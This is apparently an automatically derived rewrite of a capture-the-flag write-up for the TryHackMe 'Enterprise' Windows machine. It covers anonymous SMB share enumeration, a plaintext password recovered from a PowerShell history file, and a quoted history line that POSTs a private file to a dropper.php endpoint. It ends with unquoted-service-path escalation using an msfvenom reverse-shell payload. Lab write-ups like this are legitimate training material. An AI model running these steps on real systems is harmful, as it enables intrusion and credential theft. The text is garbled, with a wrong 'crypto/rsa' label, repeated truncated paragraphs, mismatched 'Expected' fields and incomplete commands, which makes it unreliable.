# Enterprise

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-06A4FA0433476A00`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Enterprise.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Enterprise.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to convert it so john can understand, and crack with john but unfortunaly it take long time. let it crack and move on to other. In port 7990 can see another website is hosted. its says they are moving to Git

## Concept

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to convert it so john can understand, and crack with john but unfortunaly it take long time. let it crack and move on to other. In port 7990 can see another website is hosted. its says they are moving to Git

## Objective

Reproduce the documented solution for Enterprise and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- User Flag
- User Flag (command 2)
- User Flag (command 3)
- Root Flag (Administrator)

## Tools

nmap, curl, file, john, smbclient, impacket

## Phases

### flag_recovery: User Flag

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
└─$ smbclient //enterprise.thm/Docs

lpcfg_do_global_parameter: WARNING: The "client use spnego" option is deprecated
lpcfg_do_global_parameter: WARNING: The "client ntlmv2 auth" option is deprecated
Enter WORKGROUP\mercy's password:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Mar 15 08:17:35 2021
  ..                                  D        0  Mon Mar 15 08:17:35 2021
  RSA-Secured-Credentials.xlsx        A    15360  Mon Mar 15 08:16:54 2021
  RSA-Secured-Document-PII.docx       A    18432  Mon Mar 15 08:15:24 2021

                15587583 blocks of size 4096. 9889662 blocks available
smb: \>
```

**Expected:** outputfile hashes -dc-ip enterprise.

### flag_recovery: User Flag (command 2)

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
└─$ smbclient //enterprise.thm/Users

smb: \LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\> ls
  .                                   D        0  Fri Mar 12 09:30:39 2021
  ..                                  D        0  Fri Mar 12 09:30:39 2021
  Consolehost_hisory.txt              A      424  Fri Mar 12 09:21:46 2021

                15587583 blocks of size 4096. 9905588 blocks available
smb: \LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline\>
```

**Expected:** outputfile hashes -dc-ip enterprise.

### flag_recovery: User Flag (command 3)

We can see SMB share is running, can check for readable shares. Impacket give lots of good tools to do that. smbmap -H enterprise.thm -u anonymous there are 3 share we can read, but onyl Docs and Users share is readable to us. download these 2 files, and check for other share. in LAB-ADMIN\AppData\Roaming\Microsoft\Windows\Powershell\PSReadline path you'll find file with some credential Content of Consolehost_history.txt I try to open office file using this password but no luck, then try to conv

```bash
cd C:\
mkdir monkey
cd monkey
cd ..
cd ..
cd ..
cd D:
cd D:
cd D:
D:\
mkdir temp
cd temp
echo "replication:101RepAdmin123!!">private.txt
Invoke-WebRequest -Uri http://{target_ip}/payment-details.txt
more payment-details.txt
curl -X POST -H 'Cotent-Type: ascii/text' -d .\private.txt' http://{target_ip}/dropper.php?file=itsdone.txt
del private.txt
del payment-details.txt
cd ..
del temp
cd C:\
C:\
exit
```

**Expected:** outputfile hashes -dc-ip enterprise.

### flag_recovery: Root Flag (Administrator)

Need to escalate privilege better upload winPEAS.bat check for any escalation method. Look like it have unquoted service path vulnerability, create payload with msfvenom and upload to machine. Download the payload to Windows machine and start service also start msfconsole multi/handler listener.

```bash
PS c:\Users\bitbucket> curl /reverse.exe -o "C:\Programm Files (x86)\Zero Tier\Zero.exe"

PS c:\Users\bitbucket> Start-Service zerotieroneservice
```

**Expected:** msfvenom -p windows/x64/shell_reverse_tcp LHOST= LPORT= -f exe -o reverse.exe

[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7168 bytes
Saved as: reverse.exe

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Enterprise.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Enterprise.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
